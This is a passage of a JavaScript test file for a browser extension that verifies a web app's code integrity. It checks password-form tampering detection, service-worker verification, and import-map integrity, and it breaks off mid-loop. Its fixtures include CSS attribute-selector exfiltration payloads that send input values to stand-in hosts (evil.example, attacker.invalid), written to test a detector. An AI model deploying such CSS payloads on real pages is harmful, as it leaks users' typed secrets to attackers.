  function setupRoute(pathname, elements) {
    let enabledCb = null
    let scheduled = null
    const sent = []
    const docListeners = new Map()
    const appended = []

    const sandbox = {
      location: { origin, pathname, href: `${origin}${pathname}` },
      navigator: {},
      crypto: globalThis.crypto,
      btoa: globalThis.btoa,
      TextEncoder,
      URL,
      performance: { getEntriesByType: () => [] },
      document: {
        documentElement: {
          nodeName: "HTML",
          attributes: [],
          prepend(el) {
            appended.push(el)
          }
        },
        createElement(tag) {
          return {
            tagName: tag.toUpperCase(),
            id: "",
            textContent: "",
            attrs: {},
            setAttribute(k, v) {
              this.attrs[k] = v
            }
          }
        },
        querySelectorAll(sel) {
          if (sel === "*") return elements
          if (sel.includes("input[type='password']")) {
            return elements.filter((el) => el.nodeName === "INPUT" && el.type === "password")
          }
          return []
        },
        querySelector: () => null,
        addEventListener(type, fn, capture = false) {
          const list = docListeners.get(type) || []
          list.push({ fn, capture: Boolean(capture) })
          docListeners.set(type, list)
        }
      },
      addEventListener() {},
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      fetch: async () => ({ ok: true, arrayBuffer: async () => new ArrayBuffer(0) }),
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") enabledCb = cb
            else if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb({ status: "verified", problems: [] })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox
    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })
    return {
      sent,
      docListeners,
      appended,
      flush: async () => {
        await Promise.resolve()
        if (scheduled) await scheduled()
        return sent.at(-1)
      }
    }
  }

  // 1. Explicit empty action, method, formmethod, empty formaction, and password name on /nerve -> all flagged!
  const namedPw = {
    nodeName: "INPUT",
    type: "password",
    value: "secret-pass",
    attributes: [
      { name: "type", value: "password" },
      { name: "name", value: "pw" }
    ],
    getAttribute: (k) => (k === "type" ? "password" : k === "name" ? "pw" : null),
    hasAttribute: (k) => k === "type" || k === "name"
  }
  const submitBtn = {
    nodeName: "BUTTON",
    attributes: [
      { name: "formaction", value: "   " },
      { name: "formmethod", value: "POST" }
    ],
    getAttribute: (k) => (k === "formaction" ? "   " : k === "formmethod" ? "POST" : null),
    hasAttribute: (k) => k === "formaction" || k === "formmethod"
  }
  const sneakyForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "" },
      { name: "method", value: "post" }
    ],
    getAttribute: (k) => (k === "action" ? "" : k === "method" ? "post" : null),
    hasAttribute: (k) => k === "action" || k === "method",
    elements: [namedPw, submitBtn]
  }
  namedPw.form = sneakyForm
  submitBtn.form = sneakyForm

  const badRun = setupRoute("/nerve", [sneakyForm, namedPw, submitBtn])
  const badReport = await badRun.flush()
  assert.ok(badReport.inlineHandlers?.includes("input[type=password][name]"))
  assert.ok(badReport.inlineHandlers?.includes("form:password[action]"))
  assert.ok(badReport.inlineHandlers?.includes("form:password[method=post]"))
  assert.ok(badReport.inlineHandlers?.includes("button:password[formaction]"))
  assert.ok(badReport.inlineHandlers?.includes("button:password[formmethod=post]"))

  // 2. Clean attribute-less vault form (like UnlockBanner.svelte) passes static inspection,
  //    ignores prevented submit, and blocks + locks down an UNPREVENTED native submit!
  const cleanPw = {
    nodeName: "INPUT",
    type: "password",
    value: "my-vault-password",
    disabled: false,
    readOnly: false,
    attrs: {},
    attributes: [
      { name: "type", value: "password" },
      { name: "data-vault-unlock-input", value: "" }
    ],
    getAttribute: (k) => (k === "type" ? "password" : k === "data-vault-unlock-input" ? "" : null),
    hasAttribute: (k) => k === "type" || k === "data-vault-unlock-input",
    setAttribute(k, v) {
      this.attrs[k] = v
    }
  }
  const cleanForm = {
    nodeName: "FORM",
    attributes: [],
    getAttribute: () => null,
    hasAttribute: () => false,
    elements: [cleanPw]
  }
  cleanPw.form = cleanForm

  const cleanRun = setupRoute("/nerve", [cleanForm, cleanPw])
  const initialReport = await cleanRun.flush()
  assert.equal(initialReport.inlineHandlers, undefined)

  const submitListener = cleanRun.docListeners.get("submit")?.find((l) => l.capture === false)?.fn
  assert.equal(typeof submitListener, "function", "bubble-phase submit guard must be attached")

  // Legitimate Svelte onsubmit already called preventDefault() -> allowed without lockdown
  let preventedLegit = false
  submitListener({
    target: cleanForm,
    defaultPrevented: true,
    preventDefault() {
      preventedLegit = true
    }
  })
  assert.equal(preventedLegit, false)
  assert.equal(cleanPw.disabled, false)

  // Unprevented native submit -> blocked, locked down, and flagged in report!
  let preventedNative = false
  submitListener({
    target: cleanForm,
    defaultPrevented: false,
    preventDefault() {
      preventedNative = true
    },
    stopImmediatePropagation() {}
  })
  assert.equal(preventedNative, true)
  assert.equal(cleanPw.disabled, true)
  assert.equal(cleanPw.value, "")
  assert.equal(cleanRun.appended.length, 1)
  const afterSubmitReport = await cleanRun.flush()
  assert.ok(afterSubmitReport.inlineHandlers?.includes("form:password[native-submit]"))
})

test("verifyPage verifies pinned /sw.js and marks SW-controlled resources unverifiable_service_worker without TOCTOU re-fetch", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const swBytes = encoder.encode("// signed elektrine service worker\n")
  const swHash = `sha384-${b64(new Uint8Array(await crypto.subtle.digest("SHA-384", swBytes)))}`
  const wasmBytes = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00])
  const wasmHash = `sha384-${b64(new Uint8Array(await crypto.subtle.digest("SHA-384", wasmBytes)))}`

  const releaseKeys = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"])
  const releasePubB64 = b64(new Uint8Array(await crypto.subtle.exportKey("raw", releaseKeys.publicKey)))
  const manifestObj = {
    format: "elektrine-frontend-manifest-v1",
    version: "2.0.0",
    assets: {
      "/assets/app.js": "sha384-APP",
      "/wasm/elektrine_wasm_bg.wasm": wasmHash,
      "/sw.js": swHash
    },
    inline: [],
    serviceWorkers: ["/sw.js"]
  }
  const manifestRaw = JSON.stringify(manifestObj)
  const manifestSig = b64(
    new Uint8Array(await crypto.subtle.sign({ name: "Ed25519" }, releaseKeys.privateKey, encoder.encode(manifestRaw)))
  )

  const swControlledReport = {
    tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP", hash: "sha384-SW_CONTROLLED_REJECTED" }],
    inline: [],
    resources: [{ url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: "sha384-SW_CONTROLLED_REJECTED" }],
    wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": wasmHash },
    serviceWorkers: [`${origin}/sw.js`],
    serviceWorkerControlled: true
  }

  let servedSwBytes = swBytes
  const fetchedUrls = []
  const fetchImpl = async (url) => {
    fetchedUrls.push(url)
    if (url === `${origin}/api/build-manifest`) {
      return {
        ok: true,
        status: 200,
        json: async () => ({
          version: "2.0.0",
          algorithm: "sha384",
          assets: manifestObj.assets,
          signed: { manifest: manifestRaw, signature: manifestSig }
        })
      }
    }
    if (url === `${origin}/sw.js`) {
      return {
        ok: true,
        status: 200,
        arrayBuffer: async () =>
          servedSwBytes.buffer.slice(servedSwBytes.byteOffset, servedSwBytes.byteOffset + servedSwBytes.byteLength)
      }
    }
    if (url === `${origin}/wasm/elektrine_wasm_bg.wasm` || url === `${origin}/assets/app.js`) {
      throw new Error(`TOCTOU network re-fetch must not occur for ${url}`)
    }
    return { ok: false, status: 404 }
  }

  const swWarnRes = await verifyPage(origin, swControlledReport, {
    fetchImpl,
    publicKeys: [releasePubB64],
    requireKt: false
  })
  assert.equal(swWarnRes.status, "unverifiable_service_worker")
  assert.equal(swWarnRes.warning, true)
  assert.deepEqual(swWarnRes.unverifiableResources, ["/wasm/elektrine_wasm_bg.wasm", "/assets/app.js"])
  assert.ok(swWarnRes.problems.some((p) => p.includes("/wasm/elektrine_wasm_bg.wasm")))
  assert.equal(fetchedUrls.includes(`${origin}/sw.js`), true)
  assert.equal(fetchedUrls.includes(`${origin}/wasm/elektrine_wasm_bg.wasm`), false)
  assert.equal(fetchedUrls.includes(`${origin}/assets/app.js`), false)

  // Unlisted SW-controlled resource MUST still hard-fail rather than degrade to warning
  const unlistedReport = {
    ...swControlledReport,
    resources: [
      ...swControlledReport.resources,
      { url: `${origin}/assets/evil.js`, hash: "sha384-SW_CONTROLLED_REJECTED" }
    ]
  }
  const unlistedRes = await verifyPage(origin, unlistedReport, {
    fetchImpl,
    publicKeys: [releasePubB64],
    requireKt: false
  })
  assert.equal(unlistedRes.status, "failed")
  assert.ok(unlistedRes.problems.some((p) => p.includes("/assets/evil.js")))

  // Tampered /sw.js bytes MUST fail even when /sw.js is allowlisted in manifest.serviceWorkers
  servedSwBytes = encoder.encode("// tampered sw\n")
  const tamperedRes = await verifyPage(origin, swControlledReport, {
    fetchImpl,
    publicKeys: [releasePubB64],
    requireKt: false
  })
  assert.equal(tamperedRes.status, "failed")
  assert.ok(tamperedRes.problems.some((p) => p.includes("Active Service Worker differs from the signed release: /sw.js")))
})

test("code_verify_content.js blocks auth password forms stripped of crypto hooks and detects CSS attribute-selector exfil & inline style URLs", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")

  function setupRoute(pathname, nodes, styles = []) {
    const sent = []
    const docListeners = new Map()
    const appended = []
    let scheduled = null
    let enabledCb = null

    const document = {
      documentElement: {
        nodeName: "HTML",
        attributes: [],
        prepend(el) {
          appended.push(el)
        },
        appendChild(el) {
          appended.push(el)
        }
      },
      createElement(tag) {
        return {
          nodeName: tag.toUpperCase(),
          attributes: [],
          setAttribute() {}
        }
      },
      addEventListener(type, fn, capture) {
        if (!docListeners.has(type)) docListeners.set(type, [])
        docListeners.get(type).push({ fn, capture: Boolean(capture) })
      },
      querySelector(sel) {
        if (sel.includes("input[type='password']")) {
          return nodes.find((n) => n.nodeName === "INPUT" && n.type === "password") || null
        }
        return null
      },
      querySelectorAll(sel) {
        if (sel === "*") return nodes
        if (sel === "style") return styles
        if (sel.includes("input[type='password']")) {
          return nodes.filter((n) => n.nodeName === "INPUT" && n.type === "password")
        }
        return []
      }
    }

    const sandbox = {
      TextEncoder,
      URL,
      crypto,
      btoa,
      location: { origin, href: `${origin}${pathname}`, pathname },
      document,
      navigator: {},
      performance: { getEntriesByType: () => [] },
      MutationObserver: class {
        observe() {}
        disconnect() {}
      },
      setTimeout(fn) {
        scheduled = fn
        return 1
      },
      clearTimeout() {},
      chrome: {
        runtime: {
          lastError: null,
          sendMessage(msg, cb) {
            if (msg.type === "code-verify:enabled") {
              enabledCb = cb
              return
            }
            if (msg.type === "code-verify:report") {
              sent.push(msg.report)
              cb?.({ status: "verified" })
            }
          }
        }
      }
    }
    sandbox.globalThis = sandbox
    vm.runInNewContext(contentScript, sandbox)
    enabledCb({ enabled: true })

    return {
      docListeners,
      appended,
      async flush() {
        await Promise.resolve()
        if (scheduled) {
          const fn = scheduled
          scheduled = null
          await fn()
        }
        return sent.at(-1)
      }
    }
  }

  // 1. Tampered /login form missing phx-hook="SrpLogin" / data-elektrine-crypto-form -> flagged AND submit blocked + lockdown
  const loginPw = {
    nodeName: "INPUT",
    type: "password",
    value: "hunter2",
    disabled: false,
    readOnly: false,
    attributes: [{ name: "type", value: "password" }, { name: "name", value: "user[password]" }]
  }
  const strippedLoginForm = {
    nodeName: "FORM",
    attributes: [{ name: "action", value: "/login" }, { name: "method", value: "post" }],
    getAttribute: (k) => (k === "action" ? "/login" : k === "method" ? "post" : null),
    hasAttribute: (k) => k === "action" || k === "method",
    elements: [loginPw]
  }
  loginPw.form = strippedLoginForm

  const loginRun = setupRoute("/login", [strippedLoginForm, loginPw])
  const loginReport = await loginRun.flush()
  assert.ok(loginReport.inlineHandlers?.includes("form:password[missing-crypto-hook]"))

  const captureSubmit = loginRun.docListeners.get("submit")?.find((l) => l.capture === true)?.fn
  assert.equal(typeof captureSubmit, "function", "capture-phase auth crypto-hook submit guard must be attached")
  let blocked = false
  captureSubmit({
    target: strippedLoginForm,
    preventDefault() {
      blocked = true
    },
    stopImmediatePropagation() {}
  })
  assert.equal(blocked, true)
  assert.equal(loginPw.disabled, true)
  assert.equal(loginPw.value, "")
  assert.equal(loginRun.appended.length, 1)

  // 2. Legitimate /register form with phx-hook="RegisterVault" passes and is NOT blocked on submit
  const regPw = {
    nodeName: "INPUT",
    type: "password",
    value: "strong-pw",
    disabled: false,
    attributes: [{ name: "type", value: "password" }]
  }
  const legitRegForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "/register" },
      { name: "phx-hook", value: "RegisterVault" }
    ],
    getAttribute: (k) => (k === "action" ? "/register" : k === "phx-hook" ? "RegisterVault" : null),
    hasAttribute: (k) => k === "action" || k === "phx-hook",
    elements: [regPw]
  }
  regPw.form = legitRegForm
  const regRun = setupRoute("/register", [legitRegForm, regPw])
  const regReport = await regRun.flush()
  assert.equal(regReport.inlineHandlers, undefined)
  let regBlocked = false
  const regCaptureSubmit = regRun.docListeners.get("submit")?.find((l) => l.capture === true)?.fn
  regCaptureSubmit({
    target: legitRegForm,
    preventDefault() {
      regBlocked = true
    },
    stopImmediatePropagation() {}
  })
  assert.equal(regBlocked, false)

  // 3. CSS attribute-selector exfiltration in <style> (even with same-origin .png URL) AND inline style="..." exfil
  const exfilStyle = {
    nodeName: "STYLE",
    textContent: 'input[value^="a"] { background: url("/assets/exfil-a.png"); }'
  }
  const inlineStyledDiv = {
    nodeName: "DIV",
    attributes: [
      { name: "style", value: 'background-image: url("https://attacker.invalid/leak.png")' }
    ]
  }
  const cssRun = setupRoute("/account/security", [inlineStyledDiv], [exfilStyle])
  const cssReport = await cssRun.flush()
  assert.ok(cssReport.inlineHandlers?.includes("style[attr-selector-exfil]"))
  assert.ok(cssReport.unsafeUrls?.includes("https://attacker.invalid/leak.png"))

  // 4. Med #13: /password/reset and /password/reset/:token MUST enforce formHasExpectedAuthCryptoHook
  for (const resetPath of ["/password/reset", "/password/reset/tok-abc123"]) {
    const resetPw = {
      nodeName: "INPUT",
      type: "password",
      value: "new-secret-pass",
      disabled: false,
      readOnly: false,
      attributes: [{ name: "type", value: "password" }, { name: "name", value: "user[password]" }]
    }
    const strippedResetForm = {
      nodeName: "FORM",
      attributes: [{ name: "action", value: resetPath }, { name: "method", value: "post" }],
      getAttribute: (k) => (k === "action" ? resetPath : k === "method" ? "post" : null),
      hasAttribute: (k) => k === "action" || k === "method",
      elements: [resetPw]
    }
    resetPw.form = strippedResetForm

    const resetRun = setupRoute(resetPath, [strippedResetForm, resetPw])
    const resetReport = await resetRun.flush()
    assert.ok(
      resetReport.inlineHandlers?.includes("form:password[missing-crypto-hook]"),
      `${resetPath} must flag missing-crypto-hook`
    )

    const resetCaptureSubmit = resetRun.docListeners.get("submit")?.find((l) => l.capture === true)?.fn
    let resetBlocked = false
    resetCaptureSubmit({
      target: strippedResetForm,
      preventDefault() {
        resetBlocked = true
      },
      stopImmediatePropagation() {}
    })
    assert.equal(resetBlocked, true, `${resetPath} must block native submit when crypto hook is missing`)
    assert.equal(resetPw.disabled, true)
    assert.equal(resetPw.value, "")
  }

  // Legitimate /password/reset form inside <div phx-hook="RecoveryPhraseReset"> passes cleanly
  const legitResetContainer = {
    nodeName: "DIV",
    attributes: [{ name: "phx-hook", value: "RecoveryPhraseReset" }],
    getAttribute: (k) => (k === "phx-hook" ? "RecoveryPhraseReset" : null),
    hasAttribute: (k) => k === "phx-hook",
    parentElement: null
  }
  const legitResetPw = {
    nodeName: "INPUT",
    type: "password",
    value: "strong-new-pw",
    disabled: false,
    attributes: [{ name: "type", value: "password" }]
  }
  const legitResetForm = {
    nodeName: "FORM",
    parentElement: legitResetContainer,
    attributes: [{ name: "data-recovery-phrase-form", value: "true" }],
    getAttribute: (k) => (k === "data-recovery-phrase-form" ? "true" : null),
    hasAttribute: (k) => k === "data-recovery-phrase-form",
    elements: [legitResetPw]
  }
  legitResetPw.form = legitResetForm
  const legitResetRun = setupRoute("/password/reset", [legitResetContainer, legitResetForm, legitResetPw])
  const legitResetReport = await legitResetRun.flush()
  assert.equal(legitResetReport.inlineHandlers, undefined)

  // Legitimate /password/reset/:token with data-srp-reset-form="true" passes cleanly
  const legitTokenPw = {
    nodeName: "INPUT",
    type: "password",
    value: "strong-new-pw",
    disabled: false,
    attributes: [{ name: "type", value: "password" }]
  }
  const legitTokenForm = {
    nodeName: "FORM",
    attributes: [
      { name: "action", value: "/password/reset/tok-123" },
      { name: "data-srp-reset-form", value: "true" }
    ],
    getAttribute: (k) => (k === "action" ? "/password/reset/tok-123" : k === "data-srp-reset-form" ? "true" : null),
    hasAttribute: (k) => k === "action" || k === "data-srp-reset-form",
    elements: [legitTokenPw]
  }
  legitTokenPw.form = legitTokenForm
  const legitTokenRun = setupRoute("/password/reset/tok-123", [legitTokenForm, legitTokenPw])
  const legitTokenReport = await legitTokenRun.flush()
  assert.equal(legitTokenReport.inlineHandlers, undefined)

  // 5. Med #15: CSS image-set() and -webkit-image-set() exfiltration + bare string URLs
  const imageSetExfilStyle = {
    nodeName: "STYLE",
    textContent: 'input[value^="s"] { background-image: image-set("https://evil.example/leak-s" 1x, "/api/beacon" 2x type("image/png")); }'
  }
  const webkitImageSetStyle = {
    nodeName: "STYLE",
    textContent: ".badge { background-image: -webkit-image-set('https://evil.example/wk.png' 1x); }"
  }
  const benignImageSetStyle = {
    nodeName: "STYLE",
    textContent: '.hero { background-image: image-set("/assets/hero.webp" 1x type("image/webp")); }'
  }
  const imgSetRun = setupRoute("/mail", [], [imageSetExfilStyle, webkitImageSetStyle, benignImageSetStyle])
  const imgSetReport = await imgSetRun.flush()
  assert.ok(imgSetReport.inlineHandlers?.includes("style[attr-selector-exfil]"))
  assert.ok(imgSetReport.unsafeUrls?.includes("https://evil.example/leak-s"))
  assert.ok(imgSetReport.unsafeUrls?.includes("https://mail.elektrine.test/api/beacon"))
  assert.ok(imgSetReport.unsafeUrls?.includes("https://evil.example/wk.png"))
  assert.equal(imgSetReport.unsafeUrls?.includes("https://mail.elektrine.test/assets/hero.webp"), false)
  assert.equal(imgSetReport.unsafeUrls?.some((u) => u.includes("image/webp")), false)
})

test("code_verify_content.js propagates worker/sharedworker initiatorType even when URL is also preloaded via <link>", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  const origin = "https://mail.elektrine.test"
  const workerUrl = `${origin}/assets/worker-chunk.js`
  const sent = []
  let enabledCb = null
  let scheduled = null

  const preloadLink = {
    nodeName: "LINK",
    rel: "modulepreload",
    href: workerUrl,
    integrity: "sha384-WORKER",
    attributes: [
      { name: "rel", value: "modulepreload" },
      { name: "href", value: workerUrl },
      { name: "integrity", value: "sha384-WORKER" }
    ],
    getAttribute: (k) => (k === "rel" ? "modulepreload" : k === "href" ? workerUrl : k === "integrity" ? "sha384-WORKER" : null),
    hasAttribute: (k) => k === "rel" || k === "href" || k === "integrity"
  }

  const sandbox = {
    URL,
    TextEncoder,
    Uint8Array,
    crypto,
    btoa,
    setTimeout(fn) {
      scheduled = fn
      return 1
    },
    clearTimeout() {
      scheduled = null
    },
    location: { origin, href: `${origin}/mail`, pathname: "/mail", protocol: "https:" },
    navigator: {
      serviceWorker: {
        controller: { scriptURL: `${origin}/sw.js` },
        getRegistrations: async () => []
      }
    },
    performance: {
      getEntriesByType(type) {
        if (type !== "resource") return []
        return [
          { name: workerUrl, initiatorType: "fetch" },
          { name: workerUrl, initiatorType: "worker" }
        ]
      }
    },
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    document: {
      readyState: "complete",
      documentElement: {},
      body: {},
      querySelector: () => null,
      querySelectorAll(sel) {
        if (sel.includes("link")) return [preloadLink]
        return []
      },
      addEventListener() {}
    },
    addEventListener() {},
    chrome: {
      runtime: {
        lastError: null,
        onMessage: { addListener() {} },
        sendMessage(msg, cb) {
          if (msg.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (msg.type === "code-verify:report") {
            sent.push(msg.report)
            cb?.({ status: "unverifiable_service_worker" })
          }
        }
      }
    }
  }
  sandbox.globalThis = sandbox
  vm.runInNewContext(contentScript, sandbox)
  enabledCb({ enabled: true })
  await Promise.resolve()
  if (scheduled) await scheduled()

  assert.equal(sent.length, 1)
  const workerResource = sent[0].resources.find((r) => r.url === workerUrl)
  assert.ok(workerResource, "worker resource must be retained in report.resources even when preloaded")
  assert.equal(workerResource.initiatorType, "worker")
  assert.equal(workerResource.hash, "sha384-SW_CONTROLLED_REJECTED")
})

test("checkReport defers missing <meta name='elektrine-wasm-integrity'> only while <head> is still parsing without wasm or sensitive inputs", () => {
  const manifest = {
    version: "1.2.3",
    assets: {
      "/assets/app.js": "sha384-APP",
      "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM"
    },
    inline: ["sha256-THEME"]
  }

  // 1) Mid-<head> parse (readyState === "loading" && !document.body) with valid signed scripts -> pending, NOT failed
  const pendingRes = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: ["sha256-THEME"],
      resources: [],
      hasSensitiveInputs: false,
      headParsing: true
    },
    manifest
  )
  assert.equal(pendingRes.status, "pending")
  assert.deepEqual(pendingRes.problems, [])

  // 2) Unauthorized inline script during headParsing STILL fails immediately
  const badInlineRes = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: ["sha256-EVIL"],
      resources: [],
      hasSensitiveInputs: false,
      headParsing: true
    },
    manifest
  )
  assert.equal(badInlineRes.status, "failed")
  assert.ok(badInlineRes.problems.some((p) => p.includes("sha256-EVIL")))

  // 3) Loading WASM or showing sensitive inputs during headParsing STILL fails immediately
  const wasmLoadedRes = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [{ url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: "sha384-WASM" }],
      hasSensitiveInputs: false,
      headParsing: true
    },
    manifest
  )
  assert.equal(wasmLoadedRes.status, "failed")
  assert.ok(
    wasmLoadedRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )

  const sensitiveRes = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [],
      hasSensitiveInputs: true,
      headParsing: true
    },
    manifest
  )
  assert.equal(sensitiveRes.status, "failed")
  assert.ok(
    sensitiveRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )

  // 4) Once <head> finishes (headParsing omitted/false), missing meta MUST fail closed
  const missingAfterHeadRes = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: ["sha256-THEME"],
      resources: [],
      hasSensitiveInputs: false,
      headParsing: false
    },
    manifest
  )
  assert.equal(missingAfterHeadRes.status, "failed")
  assert.ok(
    missingAfterHeadRes.problems.includes('Page is missing required <meta name="elektrine-wasm-integrity"> tag.')
  )
})

test("verifyPage closes SW TOCTOU gap via browser-enforced <script type='importmap'> integrity and rejects disallowed importmap keys", async (t) => {
  clearPinnedKtLogStatesForTests()
  t.after(() => clearPinnedKtLogStatesForTests())

  const swBytes = encoder.encode("// signed elektrine sw for importmap test\n")
  const swHash = `sha384-${b64(new Uint8Array(await crypto.subtle.digest("SHA-384", swBytes)))}`
  const assets = {
    "/assets/app.js": "sha384-APP",
    "/assets/chunk-lazy.js": "sha384-LAZY",
    "/assets/extra.css": "sha384-CSS",
    "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM",
    "/sw.js": swHash
  }
  const server = await buildKtManifestServer({
    assets,
    serviceWorkers: ["/sw.js"],
    withReleaseSignature: true
  })
  const fetchImpl = async (url, init) => {
    const parsed = new URL(url)
    if (parsed.pathname === "/sw.js") {
      return { ok: true, status: 200, arrayBuffer: async () => swBytes.buffer.slice(0) }
    }
    return server.fetchImpl(url, init)
  }

  // 1) SW-controlled dynamic JS chunk covered by browser-native importmap integrity -> verified!
  const closedJsRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [
        { url: `${origin}/assets/chunk-lazy.js`, hash: "sha384-SW_CONTROLLED_REJECTED" }
      ],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapIntegrity: {
        "/assets/app.js": "sha384-APP",
        "/assets/chunk-lazy.js": "sha384-LAZY"
      },
      importMapIntegrityEnforced: true,
      serviceWorkers: [`${origin}/sw.js`],
      serviceWorkerControlled: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(closedJsRes.status, "verified")
  assert.deepEqual(closedJsRes.problems, [])

  // 1b) High #28: SW-controlled .wasm asset MUST NOT be exempted by custom <meta name="elektrine-wasm-integrity">
  //     because browsers do not enforce SRI on custom meta tags; must stay unverifiable_service_worker!
  const swWasmRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [
        { url: `${origin}/assets/chunk-lazy.js`, hash: "sha384-SW_CONTROLLED_REJECTED" },
        { url: `${origin}/wasm/elektrine_wasm_bg.wasm`, hash: "sha384-SW_CONTROLLED_REJECTED" }
      ],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapIntegrity: {
        "/assets/app.js": "sha384-APP",
        "/assets/chunk-lazy.js": "sha384-LAZY"
      },
      importMapIntegrityEnforced: true,
      serviceWorkers: [`${origin}/sw.js`],
      serviceWorkerControlled: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(swWasmRes.status, "unverifiable_service_worker")
  assert.deepEqual(swWasmRes.unverifiableResources, ["/wasm/elektrine_wasm_bg.wasm"])

  // 2) Older browser without importmap integrity enforcement -> stays unverifiable_service_worker
  const oldBrowserRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [{ url: `${origin}/assets/chunk-lazy.js`, hash: "sha384-SW_CONTROLLED_REJECTED" }],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapIntegrity: { "/assets/chunk-lazy.js": "sha384-LAZY" },
      importMapIntegrityEnforced: false,
      serviceWorkers: [`${origin}/sw.js`],
      serviceWorkerControlled: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(oldBrowserRes.status, "unverifiable_service_worker")

  // 3) Uncovered non-JS resource under SW -> stays unverifiable_service_worker
  const uncoveredCssRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [{ url: `${origin}/assets/extra.css`, hash: "sha384-SW_CONTROLLED_REJECTED" }],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapIntegrity: { "/assets/chunk-lazy.js": "sha384-LAZY" },
      importMapIntegrityEnforced: true,
      serviceWorkers: [`${origin}/sw.js`],
      serviceWorkerControlled: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(uncoveredCssRes.status, "unverifiable_service_worker")

  // 4) Malformed importmap (e.g. containing "imports" / "scopes") or tampered integrity -> FAILS CLOSED
  const malformedRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapMalformed: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(malformedRes.status, "failed")
  assert.ok(malformedRes.problems.some((p) => p.includes('type="importmap"')))

  const tamperedRes = await verifyPage(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [],
      wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
      importMapIntegrity: { "/assets/chunk-lazy.js": "sha384-EVIL" },
      importMapIntegrityEnforced: true
    },
    { fetchImpl, ...server.verifyOpts }
  )
  assert.equal(tamperedRes.status, "failed")
  assert.ok(tamperedRes.problems.some((p) => p.includes("differs from the signed release")))

  // 5) Med #15: Web Worker / SharedWorker scripts under an allowlisted SW MUST NOT
  //    be exempted via document importMapIntegrity (browsers ignore document import maps in workers).
  for (const workerInitiator of ["worker", "sharedworker"]) {
    const workerRes = await verifyPage(
      origin,
      {
        tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
        inline: [],
        resources: [
          {
            url: `${origin}/assets/chunk-lazy.js`,
            hash: "sha384-SW_CONTROLLED_REJECTED",
            initiatorType: workerInitiator
          }
        ],
        wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
        importMapIntegrity: {
          "/assets/app.js": "sha384-APP",
          "/assets/chunk-lazy.js": "sha384-LAZY"
        },
        importMapIntegrityEnforced: true,
        serviceWorkers: [`${origin}/sw.js`],
        serviceWorkerControlled: true
      },
      { fetchImpl, ...server.verifyOpts }
    )
    assert.equal(
      workerRes.status,
      "unverifiable_service_worker",
      `${workerInitiator} resource must remain unverifiable_service_worker even when in importMapIntegrity`
    )
    assert.deepEqual(workerRes.unverifiableResources, ["/assets/chunk-lazy.js"])
  }

  // 6) H07: Query-string or hash-fragment module URLs under an allowlisted SW MUST NOT
  //    bypass import-map SRI because browsers match importmap integrity by exact full URL.
  for (const bypassUrl of [
    `${origin}/assets/chunk-lazy.js?v=evil`,
    `${origin}/assets/chunk-lazy.js#bypass`
  ]) {
